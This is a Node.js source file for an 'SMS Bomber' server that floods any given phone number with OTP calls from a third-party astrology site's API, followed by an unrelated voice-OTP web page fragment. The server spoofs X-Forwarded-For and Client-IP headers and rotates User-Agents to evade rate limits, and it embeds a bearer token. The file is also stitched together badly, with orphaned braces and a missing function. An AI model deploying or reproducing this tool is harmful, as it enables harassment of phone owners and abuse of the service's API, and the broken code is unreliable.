const express = require('express');
const axios = require('axios');
const crypto = require('crypto');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

// Middleware
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static('public'));

// API Configuration
const APIS = [
    {
        "name": "Astroyogi Send OTP",
        "url": "https://comm.astroyogi.com/api/OtpComm/SendOtp",
        "method": "POST",
        "headers": {
            "Host": "comm.astroyogi.com",
            "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Mobile Safari/537.36",
            "Accept": "application/json, text/plain, */*",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Content-Type": "application/json",
            "sec-ch-ua-platform": "\"Android\"",
            "authorization": "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJVc2VyVHlwZSI6IldlYlVzZXIiLCJFbnRpdHlJZCI6IjAiLCJTb3VyY2VVc2VyVHlwZSI6IiIsIlNvdXJjZUVudGl0eUlkIjoiIiwibmJmIjoxNzg0ODI1MzUzLCJleHAiOjE3OTI2MDEzNTN9.",
            "accept-language": "en-US",
            "sec-ch-ua": "\"Not;A=Brand\";v=\"8\", \"Chromium\";v=\"150\", \"Google Chrome\";v=\"150\"",
            "sec-ch-ua-mobile": "?1",
            "origin": "https://www.astroyogi.com",
            "sec-fetch-site": "same-site",
            "sec-fetch-mode": "cors",
            "sec-fetch-dest": "empty",
            "referer": "https://www.astroyogi.com/registration/login.aspx",
            "priority": "u=1, i"
        },
        "body": {
            "phoneCode": "91",
            "countryCode": "IN",
            "mobileNumber": "{no}",
            "platform": "Web",
            "IpAddress": "171.79.39.30",
            "requestType": "call",
            "countryCodeByHeader": "IN"
        }
    }
];

// Generate random IP
function generateRandomIP() {
    return Math.floor(Math.random() * 255) + 1 + '.' +
        Math.floor(Math.random() * 255) + '.' +
        Math.floor(Math.random() * 255) + '.' +
        (Math.floor(Math.random() * 254) + 1);
}

// Generate random User-Agent
function generateRandomUserAgent() {
    const agents = [
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36',
        'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36',
        'Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Mobile/15E148 Safari/604.1',
        'Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Mobile Safari/537.36'
    ];
    return agents[Math.floor(Math.random() * agents.length)];
}

// Make single API request
async function makeRequest(api, mobile) {
    const url = api.url.replace(/{no}/g, mobile).replace(/{cc}/g, '91').replace(/{dur}/g, '1');
    
    const headers = { ...api.headers };
    headers['X-Forwarded-For'] = generateRandomIP();
    headers['Client-IP'] = generateRandomIP();
    headers['User-Agent'] = generateRandomUserAgent();
    headers['Accept-Language'] = 'en-US,en;q=0.9';
    headers['Cache-Control'] = 'no-cache';
    headers['Pragma'] = 'no-cache';
    headers['Connection'] = 'close';

    let data = null;
    if (api.body && api.method !== 'GET') {
        data = JSON.stringify(api.body);
        data = data.replace(/{no}/g, mobile).replace(/{cc}/g, '91');
    }

    const startTime = Date.now();

    try {
        const response = await axios({
            method: api.method,
            url: url,
            headers: headers,
            data: data,
            timeout: 3000,
            maxRedirects: 2,
            validateStatus: () => true // Don't throw on any status
        });

        const timeTaken = Date.now() - startTime;

        let responseData = null;
        try {
            responseData = typeof response.data === 'string' ? JSON.parse(response.data) : response.data;
        } catch (e) {
            responseData = response.data;
        }

        return {
            name: api.name,
            httpCode: response.status,
            time: timeTaken,
            success: response.status >= 200 && response.status < 300,
            response: responseData
        };
    } catch (error) {
        return {
            name: api.name,
            httpCode: 0,
            time: 0,
            success: false,
            response: { error: error.message }
        };
    }
}

// Make concurrent requests with batching
async function makeConcurrentRequests(apis, mobile, batchSize = 80) {
    const results = [];
    const shuffledApis = [...apis].sort(() => Math.random() - 0.5);
    const batches = [];

    for (let i = 0; i < shuffledApis.length; i += batchSize) {
        batches.push(shuffledApis.slice(i, i + batchSize));
    }

    for (let batchIndex = 0; batchIndex < batches.length; batchIndex++) {
        const batch = batches[batchIndex];
        const batchPromises = batch.map(api => makeRequest(api, mobile));
        const batchResults = await Promise.allSettled(batchPromises);

        batchResults.forEach((result, index) => {
            if (result.status === 'fulfilled') {
                results.push(result.value);
            } else {
                results.push({
                    name: batch[index].name,
                    httpCode: 0,
                    time: 0,
                    success: false,
                    response: { error: 'Request failed' }
                });
            }
        });

        // Small delay between batches to prevent rate limiting
        if (batchIndex < batches.length - 1) {
            await new Promise(resolve => setTimeout(resolve, 100));
        }
    }

    return results;
}

// API Routes
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.get('/api/bomb', async (req, res) => {
    const mobile = req.query.mobile ? req.query.mobile.replace(/[^0-9]/g, '') : '';

    // Validate
    if (!mobile || mobile.length !== 10) {
        return res.status(400).json({
            success: false,
            message: 'Please enter a valid 10-digit number'
        });
    }

    try {
        const startTime = Date.now();
        const results = await makeConcurrentRequests(APIS, mobile, 100);
        const totalTime = ((Date.now() - startTime) / 1000).toFixed(2);

        const successful = results.filter(r => r.success).length;
        const failed = results.length - successful;

        res.json({
            success: true,
            message: `SMS Bombing completed on ${mobile}`,
            time: totalTime,
            stats: {
                total: results.length,
                successful: successful,
                failed: failed,
                rate: results.length > 0 ? Math.round((successful / results.length) * 100) : 0
            },
            results: results
        });
    } catch (error) {
        res.status(500).json({
            success: false,
            message: 'Error: ' + error.message
        });
    }
});

// Health check
app.get('/health', (req, res) => {
    res.json({ status: 'OK', timestamp: new Date().toISOString() });
});

// Start server
app.listen(PORT, () => {
    console.log(`🚀 SMS Bomber Server running on http://localhost:${PORT}`);
    console.log(`📱 Send GET request to /api/bomb?mobile=9876543210`);
});            padding: 12px;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: white;
            border: none;
            border-radius: 5px;
            font-size: 16px;
            cursor: pointer;
            font-weight: bold;
        }
        button:hover { opacity: 0.9; transform: scale(1.02); }
        button:disabled { opacity: 0.6; cursor: not-allowed; }
        #result {
            margin-top: 20px;
            padding: 15px;
            background: #f9f9f9;
            border-radius: 5px;
            display: none;
        }
        .success { color: green; font-weight: bold; }
        .error { color: red; font-weight: bold; }
        .loading { color: #764ba2; font-weight: bold; }
        pre {
            background: #eee;
            padding: 10px;
            border-radius: 5px;
            font-size: 12px;
            overflow-x: auto;
            margin-top: 10px;
        }
        .footer {
            text-align: center;
            margin-top: 20px;
            color: #666;
            font-size: 12px;
        }
    </style>
</head>
<body>
    <div class="container">
        <h1>📞 Voice OTP Sender</h1>
        <input type="text" id="mobile" placeholder="Enter 10-digit number" maxlength="10">
        <button id="sendBtn" onclick="sendOTP()">🚀 Send OTP</button>
        <div id="result"></div>
        <div class="footer">⚡ Powered by Astroyogi API</div>
    </div>

    <script>
        async function sendOTP() {
            const mobile = document.getElementById('mobile').value.replace(/\\D/g, '');
            const resultDiv = document.getElementById('result');
            const sendBtn = document.getElementById('sendBtn');
            
            if (mobile.length !== 10) {
                resultDiv.innerHTML = '<p class="error">❌ Please enter valid 10-digit number</p>';
                resultDiv.style.display = 'block';
                return;
            }

            sendBtn.disabled = true;
            resultDiv.innerHTML = '<p class="loading">⏳ Sending OTP...</p>';
            resultDiv.style.display = 'block';

            try {
                const res = await fetch('/api/send?mobile=' + mobile);
                const data = await res.json();
                
                if (data.success) {
                    resultDiv.innerHTML = '<p class="success">✅ OTP sent successfully!</p>';
                } else {
                    resultDiv.innerHTML = '<p class="error">❌ Failed! Status: ' + data.status + '</p>';
                }
                
                if (data.data) {
                    resultDiv.innerHTML += '<pre>' + JSON.stringify(data.data, null, 2) + '</pre>';
                }
            } catch (error) {
                resultDiv.innerHTML = '<p class="error">❌ Error: ' + error.message + '</p>';
            } finally {
                sendBtn.disabled = false;
            }
        }

        document.getElementById('mobile').addEventListener('keypress', function(e) {
            if (e.key === 'Enter') sendOTP();
        });
    </script>
</body>
</html>`;
}

export default {
    async fetch(request) {
        const url = new URL(request.url);
        
        // API Endpoint
        if (url.pathname === '/api/send') {
            const mobile = url.searchParams.get('mobile');
            if (!mobile) {
                return new Response(JSON.stringify({ error: 'Mobile number required' }), {
                    status: 400,
                    headers: { 'Content-Type': 'application/json', 'Access-Control-Allow-Origin': '*' }
                });
            }
            
            try {
                const result = await sendOTP(mobile);
                return new Response(JSON.stringify(result), {
                    headers: { 'Content-Type': 'application/json', 'Access-Control-Allow-Origin': '*' }
                });
            } catch (error) {
                return new Response(JSON.stringify({ error: error.message }), {
                    status: 500,
                    headers: { 'Content-Type': 'application/json', 'Access-Control-Allow-Origin': '*' }
                });
            }
        }
        
        // HTML Page
        return new Response(getHTML(), {
            headers: { 'Content-Type': 'text/html' }
        });
    }
};            });
        }
    }
};                status: 500,
                headers: { 'Content-Type': 'application/json' }
            });
        }
    }
};
